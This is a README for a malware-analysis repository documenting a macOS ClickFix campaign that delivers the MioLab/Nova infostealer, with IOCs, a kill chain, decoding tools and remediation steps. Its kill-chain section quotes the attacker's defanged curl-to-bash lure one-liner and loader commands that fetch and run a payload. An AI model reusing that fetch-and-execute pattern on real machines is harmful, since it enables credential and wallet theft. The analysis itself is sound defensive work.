# MioLab ("Nova") macOS ClickFix Campaign — Technical Analysis

Reverse-engineering of a macOS ClickFix / pastejacking campaign delivering the **MioLab**
(aka "Nova") infostealer, an AMOS-class macOS stealer-as-a-service. The campaign lures a target
from a Google Sites "Google Meet — Troubleshoot Audio" page into pasting a `curl | bash` one-liner
into Terminal. The loader retrieves an ad-hoc-signed C++ Mach-O stealer that phishes the macOS
login password, harvests Keychain / browser / wallet data, exfiltrates over `curl`, replaces
Ledger Live and Trezor Suite in `/Applications` with trojanized builds, and installs a persistent
`.agnt` reverse-shell agent.

A narrative walkthrough of this case for a general audience is at
<https://rayhanadev.com/blog/paste-this-to-fix-your-audio>. This repository is its technical
companion: indicators, tooling, and the reproducible analysis behind that account.

> **Warning.** This repository concerns live macOS malware. No executable samples are included;
> binaries are referenced by SHA-256 and distributed via MalwareBazaar. Do not refang and execute
> any indicator. See [HANDLING.md](HANDLING.md).

## Summary

| | |
|---|---|
| Family | MioLab / "Nova" (AMOS lineage), macOS stealer-as-a-service |
| Delivery | ClickFix / pastejacking; Google Sites lure embedding `audiotroubleshooting[.]xyz` |
| Payload | Universal (x86_64 + arm64) Mach-O, ad-hoc signed, identifier `macos-stealer-v2-…` |
| Configuration | Homemade rolling-XOR (8-byte header key, rotated 1 bit/byte); fully recovered |
| Exfil C2 | `hxxp://196.251.107[.]171:3000`, `fewfwfwfwfwf[.]info` (Cloudflare-fronted) |
| Second stage | `.agnt` reverse-shell RAT; `com.hlpr.agent` LaunchAgent persistence |
| Method | Static analysis + Unicorn emulation in an isolated Linux environment; Mach-O not executed natively |

## Kill chain

```
[1] Google Sites lure   ── whole-page embed ──►  audiotroubleshooting[.]xyz
[2] Pasted one-liner     /bin/bash -c "$(curl -fsSL hxxp://209.99.191[.]32/troubleshoot)" # <decoy>
[3] Loader (107 B)       cd $TMPDIR && curl -O .../Dezuboh && xattr -c && chmod +x && run
[4] Stealer (Dezuboh)    killall Terminal → recon → osascript password phish (dscl -authonly)
                         → file collection → ditto zip → curl exfil → Ledger/Trezor substitution
                         → .agnt drop + com.hlpr.agent persistence
```

## Repository layout

```
analysis/MATERIAL.md   Full technical writeup (defanged).
iocs/IOCs.csv          Machine-readable indicators (defanged).
artifacts/             Decoded configs, runtime command trace, disassembly, Mach-O headers,
                       entitlements, stage-2 analysis (stage2/), operator-panel recon
                       (miolab/, recon/). Text only.
tools/                 decode_config.py (config decryptor), emu.py / emu2.py (Unicorn
                       emulators), check-miolab-clickfix.sh (read-only host check).
images/                Figure screenshots.
```

## Indicators of compromise

See [iocs/IOCs.csv](iocs/IOCs.csv). All indicators are defanged (`hxxp`, `[.]`); refang within
isolated tooling only.

## Samples

Executable samples are not committed. They are referenced by SHA-256 and distributed via
MalwareBazaar / VirusTotal; see [samples/README.md](samples/README.md) and
[HANDLING.md](HANDLING.md).

## Reproducing the analysis

Retrieve artifacts to disk; never pipe to a shell; never execute the payload.

```bash
file Dezuboh.bin ; sha256sum Dezuboh.bin
llvm-objdump --macho --all-headers Dezuboh.bin       # load commands, UUID, code signature
python3 tools/decode_config.py Dezuboh.bin           # recovers C2, dialog text, target extensions
python3 tools/emu2.py 40000000                       # recovers the on-host command sequence
```

All dynamic results were obtained by emulating the binary under Unicorn in an isolated Linux
environment; the Mach-O was not run natively.

## Detection and remediation

`tools/check-miolab-clickfix.sh` is a read-only host check for this campaign's artifacts: the
`~/.hlpr/` keystore, the `com.hlpr.agent` LaunchAgent, `~/.agnt`, trojanized Ledger / Trezor
applications, the `macos-stealer-v2` / `macos-agent` signing identifiers, and delivery traces in
shell history. It makes no changes and no network connections.

If indicators are present, treat the host as compromised: from a clean device, rotate credentials
and revoke browser / 2FA / SSH / token sessions; move crypto funds using a known-good device
(treat any entered seed phrase as exposed); reinstall Ledger Live / Trezor Suite from the vendor;
and reimage the affected host.

## Disclosure

Coordinated disclosure to affected parties precedes publication. See [SECURITY.md](SECURITY.md).

## License

Documentation, analysis, IOCs, and decoded configurations: CC BY 4.0 ([LICENSE](LICENSE)). Tools
under `tools/`: MIT ([tools/LICENSE](tools/LICENSE)). Referenced trademarks (Ledger,
Trezor/SatoshiLabs, Google, Apple) are used for identification only.
